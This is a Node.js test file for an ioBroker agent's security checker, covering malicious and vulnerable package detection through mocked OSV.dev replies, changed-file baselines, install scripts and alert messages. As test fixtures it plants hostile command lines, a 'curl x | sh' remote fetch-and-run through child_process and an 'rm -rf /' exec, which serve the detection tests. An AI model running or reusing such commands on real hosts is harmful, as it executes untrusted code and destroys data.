'use strict';

// security_check, stage 1 (lib/security.js): known malicious and vulnerable versions from OSV.dev, the origin of the
// adapters, the configuration of the host. Only reads and warns.

const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const { createSecurityCheck, inventory, cvss3Score, vulnSeverity, fixedVersion } = require('../lib/security');
const { notifyText, isAlert, acceptFinding, acceptedFindings, textLanguage } = require('../lib/security-watch');

const tmp = () => fs.mkdtempSync(path.join(os.tmpdir(), 'pi-agent-sec-'));
const NOW = Date.parse('2026-12-09T10:00:00Z');

/** package-lock.json of an ioBroker root: telegram pulls in evil-pkg (hoisted) and old-lib (nested). */
const LOCK = {
    lockfileVersion: 3,
    packages: {
        '': { dependencies: { 'iobroker.telegram': '1.0.0', 'iobroker.web': '6.0.0' } },
        'node_modules/iobroker.telegram': {
            version: '1.0.0',
            dependencies: { 'evil-pkg': '^1.0.0', 'old-lib': '^2.0.0' },
        },
        'node_modules/iobroker.telegram/node_modules/old-lib': { version: '2.1.0' },
        'node_modules/iobroker.web': {
            version: '6.0.0',
            dependencies: { 'old-lib': '^3.0.0', '@s/ok': '1', 'big-lib': '1' },
        },
        'node_modules/big-lib': { version: '1.0.0' },
        'node_modules/evil-pkg': { version: '1.0.3' },
        'node_modules/old-lib': { version: '3.0.0' },
        'node_modules/@s/ok': { version: '1.0.0' },
        'node_modules/linked': { link: true, resolved: 'x' },
    },
};

function fakeAdapter({
    installedFrom = {},
    instances = {},
    hosts = ['iobroker'],
    telegramOff = false,
    versions = {},
    scripts = [],
    adminHealth = true,
    adminNative = {},
} = {}) {
    const adapters = { telegram: '1.0.0', web: '6.0.0', 'js-controller': '7.2.5', ...versions };
    const objects = {
        'system.repositories': {
            native: {
                repositories: {
                    stable: {
                        json: {
                            telegram: { version: '1.0.0' },
                            web: { version: '6.0.0' },
                            'js-controller': { version: '7.2.5' },
                        },
                    },
                },
            },
        },
        'system.config': { common: { activeRepo: ['stable'] } },
        'system.host.iobroker': { common: { installedVersion: '7.2.5' } },
        ...(adminHealth ? { 'admin.0.health.report': { type: 'state' } } : {}),
    };
    const rows = {
        adapter: Object.entries(adapters).map(([name, version]) => ({
            id: `system.adapter.${name}`,
            value: {
                common: { name, version, ...(installedFrom[name] ? { installedFrom: installedFrom[name] } : {}) },
            },
        })),
        instance: [
            {
                id: 'system.adapter.admin.0',
                value: { common: { name: 'admin', enabled: true, host: 'iobroker' }, native: adminNative },
            },
            {
                id: 'system.adapter.telegram.0',
                value: { common: { name: 'telegram', enabled: !telegramOff, host: 'iobroker' }, native: {} },
            },
            {
                id: 'system.adapter.web.0',
                value: {
                    common: { name: 'web', enabled: true, host: 'iobroker' },
                    native: { bind: '0.0.0.0', secure: true, auth: true, ...instances['web.0'] },
                },
            },
        ],
        host: hosts.map(h => ({ id: `system.host.${h}`, value: { common: {} } })),
        script: scripts.map(([id, source]) => ({ id, value: { common: { name: id.split('.').pop(), source } } })),
    };
    return {
        host: 'iobroker',
        log: { debug: () => {}, info: () => {}, warn: () => {} },
        getForeignObjectAsync: async id => objects[id] ?? null,
        getObjectViewAsync: async (design, search) => ({ rows: rows[search] }),
    };
}

/** OSV and npm as they answer: evil-pkg 1.0.3 is a known malicious version, old-lib 2.1.0 has a high vulnerability. */
function fakeNet({ osvDown = false, malicious = [] } = {}) {
    const calls = [];
    const reply = (status, body) => ({ ok: status === 200, status, json: async () => body });
    const fetchImpl = async (url, init) => {
        calls.push(url);
        if (url.startsWith('https://api.osv.dev/')) {
            if (osvDown) {
                throw new Error('getaddrinfo ENOTFOUND api.osv.dev');
            }
            if (url.endsWith('/querybatch')) {
                const { queries } = JSON.parse(init.body);
                return reply(200, {
                    results: queries.map(q => {
                        const key = `${q.package.name}@${q.version}`;
                        if (key === 'evil-pkg@1.0.3' || malicious.includes(q.package.name)) {
                            return { vulns: [{ id: 'MAL-2026-1234' }] };
                        }
                        if (key === 'big-lib@1.0.0') {
                            return {
                                vulns: [
                                    { id: 'GHSA-big1-0000-0000' },
                                    { id: 'GHSA-big2-0000-0000' },
                                    { id: 'GHSA-big3-0000-0000' },
                                ],
                            };
                        }
                        if (key === 'old-lib@2.1.0') {
                            return { vulns: [{ id: 'GHSA-aaaa-bbbb-cccc' }, { id: 'GHSA-low0-0000-0000' }] };
                        }
                        return {};
                    }),
                });
            }
            const id = decodeURIComponent(url.slice(url.lastIndexOf('/') + 1));
            const records = {
                'MAL-2026-1234': { id, summary: 'Malicious code in evil-pkg (npm)' },
                'GHSA-aaaa-bbbb-cccc': {
                    id,
                    summary: 'Prototype pollution in old-lib',
                    database_specific: { severity: 'HIGH' },
                    affected: [
                        {
                            package: { name: 'old-lib' },
                            ranges: [{ events: [{ introduced: '0' }, { fixed: '2.1.5' }] }],
                        },
                    ],
                },
                'GHSA-low0-0000-0000': { id, summary: 'minor', database_specific: { severity: 'LOW' } },
                'GHSA-big1-0000-0000': {
                    id,
                    summary: 'ReDoS in big-lib',
                    database_specific: { severity: 'HIGH' },
                    affected: [
                        {
                            package: { name: 'big-lib' },
                            ranges: [{ events: [{ introduced: '0' }, { fixed: '1.0.5' }] }],
                        },
                    ],
                },
                'GHSA-big2-0000-0000': {
                    id,
                    summary: 'Remote code execution in big-lib',
                    database_specific: { severity: 'CRITICAL' },
                    affected: [
                        {
                            package: { name: 'big-lib' },
                            ranges: [{ events: [{ introduced: '0' }, { fixed: '1.2.0' }] }],
                        },
                    ],
                },
                'GHSA-big3-0000-0000': {
                    id,
                    summary: 'Path traversal in big-lib',
                    database_specific: { severity: 'HIGH' },
                },
            };
            return reply(200, records[id]);
        }
        if (url.startsWith('https://registry.npmjs.org/')) {
            return reply(200, { versions: { '1.0.0': {}, '6.0.0': {} } });
        }
        throw new Error(`unexpected ${url}`);
    };
    return { calls, fetchImpl };
}

function setup(adapterOptions, netOptions, more = {}) {
    const root = tmp();
    fs.writeFileSync(path.join(root, 'package-lock.json'), JSON.stringify(LOCK));
    const data = tmp();
    const net = fakeNet(netOptions);
    const check = createSecurityCheck(fakeAdapter(adapterOptions), {
        rootDir: root,
        dataDir: () => data,
        osv: () => true,
        fetchImpl: net.fetchImpl,
        now: () => NOW,
        processInfo: { uid: 1000 },
        ...more,
    });
    return { check, net, root, data };
}

test('the empty placeholder npm put in place of a removed package is a note; an imitation stays critical', async () => {
    const npm = name => `https://registry.npmjs.org/${name}/-/${name}-0.0.1-security.tgz`;
    const lock = {
        lockfileVersion: 3,
        packages: {
            'node_modules/fs': { version: '0.0.1-security', resolved: npm('fs') },
            'node_modules/other-version': { version: '1.0.0-security' },
            'node_modules/with-script': {
                version: '0.0.1-security',
                resolved: npm('with-script'),
                hasInstallScript: true,
            },
            'node_modules/not-npm': { version: '0.0.1-security', resolved: 'git+ssh://git@github.com/x/not-npm.git#1' },
        },
    };
    const { check, root } = setup({}, { malicious: ['fs', 'other-version', 'with-script', 'not-npm'] });
    fs.writeFileSync(path.join(root, 'package-lock.json'), JSON.stringify(lock));
    const { findings } = await check.run();
    const by = Object.fromEntries(
        findings.filter(f => f.id.startsWith('MAL-')).map(f => [f.package, `${f.severity} ${f.kind}`]),
    );
    assert.deepEqual(by, {
        fs: 'note npm placeholder',
        'other-version': 'critical malicious package',
        'with-script': 'critical malicious package',
        'not-npm': 'critical malicious package',
    });
    assert.doesNotMatch(findings.find(f => f.package === 'fs').fix, /compromised/);
});

test('inventory: every package version with the adapters that pull it in, nested and hoisted', () => {
    const { packages, adapters } = inventory(LOCK);
    assert.equal(adapters, 2);
    const by = Object.fromEntries(packages.map(p => [`${p.name}@${p.version}`, p.adapters]));
    assert.deepEqual(by['evil-pkg@1.0.3'], ['telegram']);
    assert.deepEqual(by['old-lib@2.1.0'], ['telegram']);
    assert.deepEqual(by['old-lib@3.0.0'], ['web']);
    assert.deepEqual(by['@s/ok@1.0.0'], ['web']);
    assert.equal(by.linked, undefined, 'links are no packages');
    assert.equal(inventory({ lockfileVersion: 1, dependencies: {} }), null);
});

test('a known malicious version is critical, a high vulnerability is listed with its fix, low ones are not', async () => {
    const { check } = setup();
    const result = await check.run('full');
    const mal = result.findings.find(f => f.id === 'MAL-2026-1234');
    assert.equal(mal.severity, 'critical');
    assert.equal(mal.kind, 'malicious package');
    assert.equal(`${mal.package}@${mal.version}`, 'evil-pkg@1.0.3');
    assert.equal(mal.adapter, 'telegram');
    assert.match(mal.fix, /compromised/);
    assert.equal(result.findings[0].severity, 'critical', 'the worst first');

    const vuln = result.findings.find(f => f.id === 'GHSA-aaaa-bbbb-cccc');
    assert.equal(vuln.severity, 'high');
    assert.match(vuln.fix, /old-lib 2\.1\.5 or newer/);
    assert.ok(!result.findings.some(f => f.id === 'GHSA-low0-0000-0000'), 'low severity is not reported');
    assert.deepEqual(result.counts, { critical: 2, high: 1 });
    assert.deepEqual(result.notChecked, []);
    assert.match(result.limit, /does not prove that the system is clean/);
});

test('an adapter installed from a file or GitHub is a note, not an alarm', async () => {
    const { check } = setup({
        installedFrom: { telegram: '/tmp/iobroker-cmd-x/iobroker.telegram-1.0.0.tgz', web: 'iobroker.web@6.0.0' },
    });
    const result = await check.run('quick');
    const origin = result.findings.filter(f => f.kind === 'origin');
    assert.deepEqual(
        origin.map(f => [f.severity, f.adapter, f.id]),
        [['note', 'telegram', 'installed-from-elsewhere']],
    );
    assert.match(origin[0].detail, /iobroker\.telegram-1\.0\.0\.tgz/);
});

test('the time of the check is given in the time zone of the house', async () => {
    const { check } = setup({}, {}, { timeZone: () => 'Europe/Berlin' });
    const result = await check.run('quick');
    assert.equal(result.checkedAt, '2026-12-09 11:00 (Europe/Berlin)');
});

test('OSV not reachable: the report comes with "not checked: OSV" instead of an error', async () => {
    const { check } = setup({}, { osvDown: true });
    const result = await check.run('full');
    assert.ok(
        result.notChecked.some(n => /^OSV: osv\.dev could not be reached/.test(n)),
        result.notChecked.join('\n'),
    );
    assert.ok(!result.findings.some(f => f.kind.endsWith('package')));
});

test('a repeated check gives the same result and asks the network only once a day', async () => {
    const { check, net } = setup();
    const first = await check.run('full');
    const asked = net.calls.length;
    const second = await check.run('full');
    assert.equal(first.firstCheck, true);
    assert.equal(second.lastCheck, first.checkedAt, 'the second check counts "new" against the first');
    assert.deepEqual(second.findings, first.findings, 'nothing new');
    assert.deepEqual(second.counts, first.counts);
    assert.equal(net.calls.length, asked, 'the second check is answered from the cache');
});

test('an adapter updated to a version published after the list was read is not reported; a missing one is', async () => {
    const { check, net, root, data } = setup();
    await check.run('full'); // the list of versions is read and kept for a day
    let published = ['1.0.0'];
    let npmDown = false;
    const asked = [];
    const fetchImpl = async (url, init) => {
        if (url !== 'https://registry.npmjs.org/iobroker.telegram') {
            return net.fetchImpl(url, init);
        }
        asked.push(url);
        if (npmDown) {
            throw new Error('getaddrinfo ENOTFOUND registry.npmjs.org');
        }
        return {
            ok: true,
            status: 200,
            json: async () => ({ versions: Object.fromEntries(published.map(v => [v, {}])) }),
        };
    };
    const updated = createSecurityCheck(fakeAdapter({ versions: { telegram: '1.0.1' } }), {
        rootDir: root,
        dataDir: () => data,
        osv: () => true,
        fetchImpl,
        now: () => NOW + 3_600_000,
        processInfo: { uid: 1000 },
    });
    const missing = result => result.findings.filter(f => f.id === 'version-not-on-npm').map(f => f.package);

    npmDown = true;
    const offline = await updated.run('full');
    assert.deepEqual(missing(offline), [], 'the old list proves nothing');
    assert.ok(offline.notChecked.some(n => /^npm: .*telegram/.test(n)));

    npmDown = false;
    assert.deepEqual(missing(await updated.run('full')), ['iobroker.telegram'], 'really not on npm');

    published = ['1.0.0', '1.0.1'];
    assert.deepEqual(missing(await updated.run('full')), [], 'published since the list was read');
    const count = asked.length;
    await updated.run('full');
    assert.equal(asked.length, count, 'the current list is kept again');
});

test('quick uses no network; OSV switched off is named', async () => {
    const quick = setup();
    const result = await quick.check.run('quick');
    assert.equal(quick.net.calls.length, 0);
    assert.ok(result.notChecked.some(n => /not asked in the quick check/.test(n)));

    const off = setup({}, {}, { osv: () => false });
    const full = await off.check.run('full');
    assert.ok(!off.net.calls.some(u => u.includes('osv.dev')));
    assert.ok(full.notChecked.some(n => /switched off in the settings/.test(n)));
});

test('configuration: root; logins, HTTPS and Node.js are left to the page "Health" of admin; other hosts not checked', async () => {
    const { check } = setup(
        { instances: { 'web.0': { auth: false, secure: false, bind: '0.0.0.0' } }, hosts: ['iobroker', 'pi2'] },
        {},
        { processInfo: { uid: 0 } },
    );
    const result = await check.run('quick');
    const ids = result.findings.filter(f => f.kind === 'configuration').map(f => `${f.severity} ${f.id}`);
    assert.deepEqual(ids, ['high runs-as-root']);
    assert.ok(result.notChecked.some(n => /^host pi2: only the host of pi-agent/.test(n)));
    assert.ok(!result.notChecked.some(n => n.startsWith('settings:')), 'admin has the page');
});

test('an admin without the page "Health", or with it switched off, is named as not checked', async () => {
    for (const options of [{ adminHealth: false }, { adminNative: { disableHealth: true } }]) {
        const result = await setup(options).check.run('quick');
        assert.ok(result.notChecked.some(n => /^settings: logins, HTTPS and the Node\.js version/.test(n)));
    }
});

test('a missing package-lock.json is named, the rest is still checked', async () => {
    const { check, root } = setup();
    fs.rmSync(path.join(root, 'package-lock.json'));
    const result = await check.run('quick');
    assert.ok(result.notChecked.some(n => /package-lock\.json could not be read/.test(n)));
    assert.equal(result.packages, 0);
});

test('without package-lock.json the list npm keeps in node_modules is used', async () => {
    const { check, root } = setup();
    const lockFile = path.join(root, 'package-lock.json');
    const { '': _root, ...packages } = LOCK.packages;
    fs.mkdirSync(path.join(root, 'node_modules'), { recursive: true });
    fs.renameSync(lockFile, path.join(root, 'node_modules', '.package-lock.json'));
    fs.writeFileSync(path.join(root, 'node_modules', '.package-lock.json'), JSON.stringify({ packages }));
    const result = await check.run('full');
    assert.deepEqual(
        result.notChecked.filter(n => n.startsWith('packages')),
        [],
    );
    const mal = result.findings.find(f => f.kind === 'malicious package');
    assert.equal(`${mal.package} ${mal.adapter}`, 'evil-pkg telegram');

    // a package-lock.json npm is writing at the moment is an error, not a reason to take the other list
    fs.writeFileSync(lockFile, '{ "packages": ');
    const broken = await check.run('quick');
    assert.ok(broken.notChecked.some(n => /package-lock\.json could not be read/.test(n)));
});

test('the first list of packages after checks without one is the baseline, not a flood of new packages', async () => {
    const withScript = version => ({
        packages: {
            ...LOCK.packages,
            'node_modules/native-lib': { version, hasInstallScript: true },
        },
    });
    const first = setup();
    fs.rmSync(path.join(first.root, 'package-lock.json'));
    await first.check.run('full');
    const listed = await again(first, undefined, withScript('1.0.0')).run('full');
    assert.equal(listed.findings.filter(f => f.kind === 'install script').length, 0);
    const later = await again(first, undefined, withScript('1.1.0')).run('full');
    assert.deepEqual(
        later.findings.filter(f => f.kind === 'install script').map(f => `${f.package} ${f.version}`),
        ['native-lib 1.1.0'],
    );
});

test('severity from CVSS 3 when the database names none, and the fixed version', () => {
    assert.equal(cvss3Score('CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H'), 9.8);
    assert.equal(cvss3Score('CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N'), 6.1);
    assert.equal(cvss3Score('CVSS:4.0/AV:N'), null);
    assert.equal(
        vulnSeverity({
            id: 'X',
            severity: [{ type: 'CVSS_V3', score: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H' }],
        }),
        'critical',
    );
    assert.equal(vulnSeverity({ id: 'MAL-1' }), 'critical');
    assert.equal(vulnSeverity({ id: 'X' }), '');
    const vuln = {
        affected: [{ package: { name: 'a' }, ranges: [{ events: [{ fixed: '1.2.0' }, { fixed: '2.0.1' }] }] }],
    };
    assert.equal(fixedVersion(vuln, 'a', '1.5.0'), '2.0.1');
    assert.equal(fixedVersion(vuln, 'b', '1.5.0'), '');
});

test('one finding per package version: the worst severity, all advisories, the version that fixes them all', async () => {
    const { check } = setup();
    const result = await check.run('full');
    const big = result.findings.filter(f => f.package === 'big-lib');
    assert.equal(big.length, 1);
    assert.equal(big[0].severity, 'critical');
    assert.equal(big[0].id, 'GHSA-big2-0000-0000, GHSA-big1-0000-0000, GHSA-big3-0000-0000');
    assert.match(big[0].detail, /^3 known vulnerabilities, the worst: Remote code execution in big-lib\.$/);
    assert.match(big[0].fix, /big-lib 1\.2\.0 or newer .*; for 1 of them no fixed version is known yet/);
});

test('an adapter without an enabled instance on this host is marked (off), and so is its package finding', async () => {
    const { check } = setup({ telegramOff: true, installedFrom: { telegram: 'https://github.com/x/telegram' } });
    const result = await check.run('full');
    const mal = result.findings.find(f => f.kind === 'malicious package');
    assert.equal(mal.adapter, 'telegram (off)');
    const old = result.findings.find(f => f.package === 'old-lib');
    assert.match(old.detail, /None of these adapters has an enabled instance on this host/);
    const big = result.findings.find(f => f.package === 'big-lib');
    assert.doesNotMatch(big.detail, /enabled instance/, 'web runs');
    assert.equal(result.findings.find(f => f.id === 'installed-from-elsewhere').adapter, 'telegram (off)');
});

/** A second check on the same root and data directory, as after a restart or a day later. */
function again(first, adapterOptions, lock, netOptions) {
    if (lock) {
        fs.writeFileSync(path.join(first.root, 'package-lock.json'), JSON.stringify(lock));
    }
    return createSecurityCheck(fakeAdapter(adapterOptions), {
        rootDir: first.root,
        dataDir: () => first.data,
        osv: () => true,
        fetchImpl: fakeNet(netOptions).fetchImpl,
        now: () => NOW + (netOptions ? 3 * 86_400_000 : 3_600_000),
        timeZone: () => 'Europe/Berlin',
        processInfo: { uid: 1000 },
    });
}

test('stage 2: a code file changed without a new version is high, reported until it is as before again', async () => {
    const first = setup();
    const file = path.join(first.root, 'node_modules', 'iobroker.telegram', 'main.js');
    fs.mkdirSync(path.dirname(file), { recursive: true });
    fs.writeFileSync(file, 'module.exports = 1;');
    fs.writeFileSync(path.join(path.dirname(file), 'README.md'), 'docs');
    const base = await first.check.run('quick');
    assert.equal(base.firstCheck, true);
    assert.equal(base.newFindings, 0, 'the first check marks nothing new');

    fs.writeFileSync(file, 'module.exports = require("child_process").exec("curl x | sh");');
    fs.writeFileSync(path.join(path.dirname(file), 'README.md'), 'other docs');
    const second = await again(first).run('quick');
    const changed = second.findings.filter(f => f.kind === 'changed files');
    assert.deepEqual(
        changed.map(f => [f.severity, f.package, f.version, f.adapter, f.new]),
        [['high', 'iobroker.telegram', '1.0.0', 'telegram', true]],
    );
    assert.match(changed[0].detail, /main\.js/);
    assert.doesNotMatch(changed[0].detail, /README/, 'only code files');
    assert.ok(second.lastCheck);

    const third = await again(first).run('quick');
    const still = third.findings.filter(f => f.kind === 'changed files');
    assert.equal(still.length, 1, 'still reported');
    assert.equal(still[0].new, undefined, 'but no longer new');

    fs.writeFileSync(file, 'module.exports = 1;');
    const restored = await again(first).run('quick');
    assert.equal(restored.findings.filter(f => f.kind === 'changed files').length, 0);
});

test('a second change of the same package is a new finding, also after the first one was accepted', async () => {
    const first = setup();
    const file = path.join(first.root, 'node_modules', 'iobroker.telegram', 'main.js');
    fs.mkdirSync(path.dirname(file), { recursive: true });
    fs.writeFileSync(file, 'module.exports = 1;');
    await first.check.run('quick');
    fs.writeFileSync(file, 'module.exports = "my patch";');
    const changed = (await again(first).run('quick')).findings.find(f => f.kind === 'changed files');
    acceptFinding(first.data, changed.key, { now: NOW });
    fs.writeFileSync(file, 'module.exports = "somebody else";');
    const later = (await again(first).run('quick')).findings.filter(f => f.kind === 'changed files');
    assert.deepEqual(
        later.map(f => f.new),
        [true],
    );
});

test('a part that could not be checked keeps what was seen and accepted', async () => {
    const lockFile = first => path.join(first.root, 'package-lock.json');
    const first = setup({ scripts: [['script.js.a', 'exec("ls")']] });
    const scripts = { scripts: [['script.js.a', 'exec("ls")']] };
    const file = path.join(first.root, 'node_modules', 'iobroker.telegram', 'main.js');
    fs.mkdirSync(path.dirname(file), { recursive: true });
    fs.writeFileSync(file, 'module.exports = 1;');
    const base = await first.check.run('full');
    const vulnerable = base.findings.find(f => f.kind === 'vulnerable package');
    acceptFinding(first.data, vulnerable.key, { now: NOW });

    const offline = await again(first, scripts, undefined, { osvDown: true }).run('full');
    assert.ok(offline.notChecked.some(n => n.startsWith('OSV')));
    const online = await again(first, scripts).run('full');
    assert.equal(online.newFindings, 0, 'the known malicious package is not new after a check without OSV');
    assert.equal(online.accepted, 1, 'the accepted one stays accepted');

    // npm writes package-lock.json while an adapter is installed
    fs.writeFileSync(lockFile(first), '{ "packages": ');
    const broken = await again(first, scripts).run('full');
    assert.ok(broken.notChecked.some(n => n.startsWith('packages')));
    fs.writeFileSync(file, 'module.exports = 2;');
    const after = await again(first, scripts, LOCK).run('full');
    assert.deepEqual(
        after.findings.filter(f => f.new).map(f => f.kind),
        ['changed files'],
        'the baseline of the files is still there',
    );
    assert.equal(after.accepted, 1);
});

test('accepted findings: left out of findings, counts and messages until they change; malicious ones stay', async () => {
    const first = setup();
    const file = path.join(first.root, 'node_modules', 'iobroker.telegram', 'main.js');
    fs.mkdirSync(path.dirname(file), { recursive: true });
    fs.writeFileSync(file, 'module.exports = 1;');
    await first.check.run('full');
    fs.writeFileSync(file, 'module.exports = 2;');
    const second = await again(first).run('full');
    const changed = second.findings.find(f => f.kind === 'changed files');
    assert.ok(changed?.key, 'every finding has its key');
    assert.throws(() => acceptFinding(first.data, 'origin|x|y|1|z', { now: NOW }), /no finding of the last check/);
    const malicious = second.findings.find(f => f.kind === 'malicious package');
    assert.ok(malicious);
    assert.throws(() => acceptFinding(first.data, malicious.key, { now: NOW }), /cannot be accepted/);

    const done = acceptFinding(first.data, changed.key, { now: NOW, note: 'my own patch' });
    assert.deepEqual([done.kind, done.what, done.accepted], ['changed files', 'iobroker.telegram 1.0.0', true]);
    const third = await again(first).run('full');
    assert.equal(third.findings.filter(f => f.kind === 'changed files').length, 0, 'left out');
    assert.equal(third.accepted, 1);
    assert.equal(third.counts.high, second.counts.high - 1, 'not counted');
    assert.deepEqual(
        acceptedFindings(first.data, () => 'T').map(a => [a.what, a.acceptedAt, a.note]),
        [['iobroker.telegram 1.0.0', 'T', 'my own patch']],
        'still accepted after a check',
    );
    const quick = await again(first).run('quick');
    assert.equal(quick.accepted, 1, 'also in a quick check');

    acceptFinding(first.data, changed.key, { now: NOW, undo: true });
    const fourth = await again(first).run('full');
    assert.equal(fourth.findings.filter(f => f.kind === 'changed files').length, 1, 'reported again');
    assert.equal(fourth.accepted, undefined);
    assert.throws(() => acceptFinding(first.data, changed.key, { now: NOW, undo: true }), /is not accepted/);
});

test('the language of a chat from what the user wrote', () => {
    assert.equal(textLanguage('проверь безопасность'), 'ru');
    assert.equal(textLanguage('Ist mein System sicher? Bitte prüfen'), 'de');
    assert.equal(textLanguage('please check the security of my system'), 'en');
    assert.equal(textLanguage('ok 👍'), '');
});

test('stage 2: a new package version or integrity is a new baseline, not a change', async () => {
    const first = setup();
    const file = path.join(first.root, 'node_modules', 'iobroker.web', 'main.js');
    fs.mkdirSync(path.dirname(file), { recursive: true });
    fs.writeFileSync(file, 'a');
    await first.check.run('quick');
    fs.writeFileSync(file, 'bb');
    const lock = structuredClone(LOCK);
    lock.packages['node_modules/iobroker.web'].integrity = 'sha512-other';
    const result = await again(first, {}, lock).run('quick');
    assert.equal(result.findings.filter(f => f.kind === 'changed files').length, 0);
});

test('stage 2: new adapter versions, new install scripts and changed scripts with risky calls', async () => {
    const first = setup({ scripts: [['script.js.common.lights', 'setState("x", 1);']] });
    await first.check.run('quick');
    const lock = structuredClone(LOCK);
    lock.packages['node_modules/iobroker.telegram'].version = '1.1.0';
    lock.packages['node_modules/iobroker.telegram'].dependencies['native-thing'] = '1';
    lock.packages['node_modules/native-thing'] = { version: '2.0.0', hasInstallScript: true };
    const dir = path.join(first.root, 'node_modules', 'native-thing');
    fs.mkdirSync(dir, { recursive: true });
    fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({ scripts: { install: 'node-gyp rebuild' } }));
    const result = await again(
        first,
        {
            versions: { telegram: '1.1.0' },
            scripts: [
                ['script.js.common.lights', 'require("child_process").exec("rm -rf /");'],
                ['script.js.common.new', 'log("hello");'],
            ],
        },
        lock,
    ).run('quick');
    const pick = kind => result.findings.filter(f => f.kind === kind);
    assert.deepEqual(
        pick('new').map(f => [f.id, f.version]),
        [['new-adapter-version', '1.1.0']],
    );
    assert.match(pick('new')[0].detail, /updated from 1\.0\.0 to 1\.1\.0 since the last check \(2026-12-09 11:00/);
    assert.deepEqual(
        pick('install script').map(f => [f.severity, f.package, f.new]),
        [['medium', 'native-thing', true]],
    );
    assert.match(pick('install script')[0].detail, /install: "node-gyp rebuild"/);
    assert.deepEqual(
        pick('script').map(f => [f.severity, f.id]),
        [['medium', 'changed-script']],
        'the new script without risky calls is not reported',
    );
    assert.match(pick('script')[0].detail, /exec, child_process/);
});

test('stage 2: a quick check keeps the findings of OSV as seen, so the next full check does not call them new', async () => {
    const first = setup();
    await first.check.run('full');
    await again(first).run('quick');
    const full = await again(first).run('full');
    assert.ok(full.findings.some(f => f.kind === 'malicious package'));
    assert.equal(full.newFindings, 0);
});

test('stage 2: the message of the automatic check', () => {
    const report = {
        host: 'iobroker',
        counts: { critical: 1, high: 2, note: 3 },
        firstCheck: true,
        newFindings: 0,
        findings: [
            {
                severity: 'critical',
                kind: 'malicious package',
                package: 'evil',
                version: '1',
                adapter: 'x',
                detail: 'Bad. More',
                fix: '',
                id: 'MAL-1',
            },
        ],
    };
    // @ts-expect-error a part of a report
    assert.match(
        notifyText(report, 'ru'),
        /^Проверка безопасности iobroker включена\. Сейчас найдено: 1 критично, 2 высокий\./,
    );
    // @ts-expect-error a part of a report
    assert.equal(isAlert(report), true);
    const later = { ...report, firstCheck: undefined, newFindings: 1 };
    later.findings = [
        {
            ...report.findings[0],
            severity: 'medium',
            kind: 'script',
            package: '',
            adapter: 'javascript',
            detail: 'The script a was changed. Look',
            new: true,
        },
        { ...report.findings[0], severity: 'note', new: true },
        { ...report.findings[0] },
    ];
    // @ts-expect-error a part of a report
    const text = notifyText(later, 'en');
    assert.equal(
        text,
        'Security check of iobroker: 1 new finding(s).\n🟡 javascript: The script a was changed.\nWhat it means and what to do: ask the agent "check the security".',
    );
    // @ts-expect-error a part of a report
    assert.equal(isAlert(later), false);
    // @ts-expect-error a part of a report
    assert.equal(notifyText({ ...later, findings: [] }, 'en'), '');
});

test('stage 3: the findings of the behaviour watch are part of the report; switched off is named', async () => {
    const finding = {
        severity: 'high',
        kind: 'suspicious connection',
        adapter: 'io.x.0',
        package: '',
        version: '',
        id: 'mining port io.x.0 -> 1.2.3.4:3333',
        detail: 'd',
        fix: 'f',
    };
    const on = setup(
        {},
        {},
        { behaviour: () => ({ findings: () => ({ findings: [finding], notChecked: ['learning'] }) }) },
    );
    const result = await on.check.run('quick');
    assert.ok(result.findings.some(f => f.kind === 'suspicious connection'));
    assert.ok(result.notChecked.includes('learning'));
    const off = setup({}, {}, { behaviour: () => null });
    assert.ok((await off.check.run('quick')).notChecked.some(n => /switched off in the settings/.test(n)));
});
